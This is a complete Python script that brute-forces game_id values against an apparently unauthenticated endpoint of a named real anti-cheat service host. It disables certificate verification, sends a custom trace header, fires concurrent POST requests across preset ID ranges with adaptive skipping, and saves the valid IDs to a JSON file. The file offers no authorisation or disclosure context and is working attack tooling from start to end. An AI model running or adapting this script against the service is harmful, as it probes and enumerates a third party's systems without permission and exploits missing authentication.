#!/usr/bin/env python3
"""Async brute-force game_id via no-auth puv_record. Adaptive dead-range skipping."""

import asyncio
import json
import ssl
import sys
import time
from urllib.request import Request, urlopen
from urllib.error import URLError
from concurrent.futures import ThreadPoolExecutor

HOST = "https://intl.anticheatexpert.com"
ENDPOINT = "/ibox_2592/cgi/puv_record"
CTX = ssl._create_unverified_context()

DEFAULT_RANGES = [
    (1, 1000),
    (1000, 5000),
    (5000, 10000),
    (10000, 25000),
    (24000, 24375),
    (25000, 50000),
    (6090000, 6100000),
]

DEAD_THRESHOLD = 50
BOUNDARY_THRESHOLD = 200

def check_id(game_id):
    try:
        req = Request(
            f"{HOST}{ENDPOINT}",
            data=f"game_id={game_id}".encode(),
            headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "Ibox-Request-Trace": "bw==",
            },
            method="POST",
        )
        resp = urlopen(req, timeout=10, context=CTX)
        body = resp.read().decode()
        data = json.loads(body)
        return game_id, data.get("code", -1) == 0
    except Exception:
        return game_id, False

def scan_range(start, end, live_ids, executor):
    consecutive_miss = 0
    found_any = False
    count = 0
    t0 = time.time()

    for gid in range(start, end + 1):
        future = executor.submit(check_id, gid)
        gid_result, is_live = future.result()
        count += 1

        if is_live:
            live_ids.append(gid_result)
            consecutive_miss = 0
            found_any = True
            print(f"  [+] {gid_result} LIVE")
        else:
            consecutive_miss += 1

        if not found_any and consecutive_miss >= DEAD_THRESHOLD:
            elapsed = time.time() - t0
            rps = count / elapsed if elapsed > 0 else 0
            print(f"  [.] {start}-{end}: {count}/{end-start+1} dead={consecutive_miss} ~{rps:.0f}rps SKIP")
            return

        if found_any and consecutive_miss >= BOUNDARY_THRESHOLD:
            elapsed = time.time() - t0
            rps = count / elapsed if elapsed > 0 else 0
            print(f"  [.] {start}-{end}: {count}/{end-start+1} live={len(live_ids)} boundary ~{rps:.0f}rps STOP")
            return

        if count % 500 == 0:
            elapsed = time.time() - t0
            rps = count / elapsed if elapsed > 0 else 0
            print(f"  [.] {start}-{end}: {count}/{end-start+1} live={len(live_ids)} ~{rps:.0f}rps")

def main():
    output = "live_game_ids.json"
    if len(sys.argv) > 1:
        output = sys.argv[1]

    print(f"[*] ACE game_id brute-force (no auth)")
    print(f"[*] {len(DEFAULT_RANGES)} ranges, adaptive skipping")
    print(f"[*] Dead threshold: {DEAD_THRESHOLD}, boundary: {BOUNDARY_THRESHOLD}\n")

    all_live = []
    executor = ThreadPoolExecutor(max_workers=10)

    for start, end in DEFAULT_RANGES:
        before = len(all_live)
        print(f"[>] Range {start}-{end} ({end-start+1} IDs)")
        scan_range(start, end, all_live, executor)
        found = len(all_live) - before
        print(f"    Found {found} live in this range\n")

    executor.shutdown()

    result = {
        "scan_date": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "ranges_scanned": [f"{s}-{e}" for s, e in DEFAULT_RANGES],
        "total_live": len(all_live),
        "ids": sorted(all_live),
    }

    with open(output, "w") as f:
        json.dump(result, f, indent=2)

    print(f"[*] Done. {len(all_live)} live IDs saved to {output}")

if __name__ == "__main__":
    main()
